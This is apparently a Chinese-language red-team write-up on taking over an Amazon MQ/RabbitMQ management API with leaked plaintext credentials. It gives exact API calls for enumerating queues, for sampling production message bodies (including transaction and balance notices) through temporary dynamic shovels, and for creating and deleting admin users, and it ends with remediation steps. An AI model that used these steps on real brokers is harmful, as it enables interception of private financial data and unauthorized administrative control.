# Amazon MQ / RabbitMQ 4.x：管理面接管 + 动态 shovel 消息采样

## 一句话
管理面在 broker 端点 `443` 的 `/api/*`（HTTP Basic，仅 VPC Endpoint 可达），配置中心明文 `amqps://user:pass@...` 可直接验活；`tags=[administrator]` 即全接管。除只读拓扑外，可用**动态 shovel + 反向回灌**可控地截获生产消息正文（含交易/余额通知明文），并可建删管理员用户。

## Step 1 判活（2 个请求）
- `GET /api/overview` → 200 + `management_version` / `object_totals`
- `GET /api/whoami` → `{"tags":["administrator"]}`
- 指纹：`/api/users` 含 `monitoring-AWS-OWNED-DO-NOT-DELETE` 即 Amazon MQ 托管。

## Step 2 拓扑取证（只读）
`/api/queues?columns=name,type,arguments,messages,messages_ready,consumers,message_stats`、`/api/exchanges`、`/api/bindings/%2F`、`/api/connections?columns=name,peer_host,user,client_properties`、`/api/nodes`、`/api/shovels`。
要点：默认交换机 `""`（direct）按 routing_key=队列名分发；`message_stats.publish_details.rate` 可判断哪个队列是热队列（本例 ansiox.visitor.queue≈50/s、WK_MESSAGE_QUEUE≈5/s、MESSAGE_OUTBOUND_QUEUE≈3.6/s）。

## Step 3 消息正文采样（核心，任何 RabbitMQ 均适用）
直连 `basic.get` 对 SAC 队列失败（405 RESOURCE_LOCKED），对 ready=0 的队列返回 []。改为：
1. 建临时 classic 队列 `zzcapN`（非持久、TTL、max-length）。
2. 建动态 shovel（`/api/parameters/shovel/%2F/<name>`）：src=目标生产队列 → dest=zzcapN，`src-prefetch-count` 2~5，`ack-mode=on-publish`，URI 用 `amqps://user:pass@127.0.0.1:5671/%2f?verify=verify_none`。
3. 数秒后 `DELETE` shovel 停止采样。
4. `POST /api/queues/%2F/zzcapN/get {"ackmode":"reject_requeue_true",...}` 读取；消息体里的业务 payload 常再套一层 base64（如 wukong IM：外层 JSON 数组，内层 `payload` 为 base64 的 JSON）。
5. **无损恢复**：建反向 shovel（src=zzcapN → dest=原生产队列）把消息放回，回读临时队列 `messages=0` 后删除临时队列与参数。

注意事项：
- 单次采样窗口控制在 3~5 秒、prefetch ≤5，减少对生产消费的影响；每次都必须回灌并核实原始队列清单恢复。
- 动态 shovel 在被声明的节点运行；多节点集群注意 `/api/shovels` 里实例数与状态。
- Amazon MQ 关闭了 `/api/tracing`（firehose），不要指望 `amq.rabbitmq.trace` 绑队列能收消息。
- SAC 队列（`x-single-active-consumer=true`）对新增消费者不投递，采样必 0 条——不要为了取正文去删改生产队列。

## Step 4 写面验证（谨慎、可逆）
`PUT /api/users/<name> {"password":"...","tags":"administrator"}` → 201，whoami 验证后 `DELETE /api/users/<name>` → 204。用于证明「可持久化」，不在生产留后门。
同理可建/删 vhost、policy、shovel；publish/purge 会改业务数据，除非明确授权不要做。

## 判据与坑
| 现象 | 含义 |
|---|---|
| 443 连不通、公网 DNS 可解析 | 正常，必须 VPC 内打 |
| 401 not_authorized | 凭据错或打到自建 15672 |
| `/get` 返回 [] | ready=0（不是没权限），用 shovel 采样 |
| 405 RESOURCE_LOCKED | quorum+SAC 不支持 basic.get |
| 无回显 | 漏 SNI/-servername、Host 头、`Connection: close` 或结尾空行 |

## 修复
轮换配置中心内 AMQP 口令；Nacos 开鉴权并加密配置；应用使用最小权限账号（仅指定队列 configure/write/read）；管理面限制来源网段；对 `PUT /api/users`、`PUT /api/parameters/shovel` 等管理调用告警。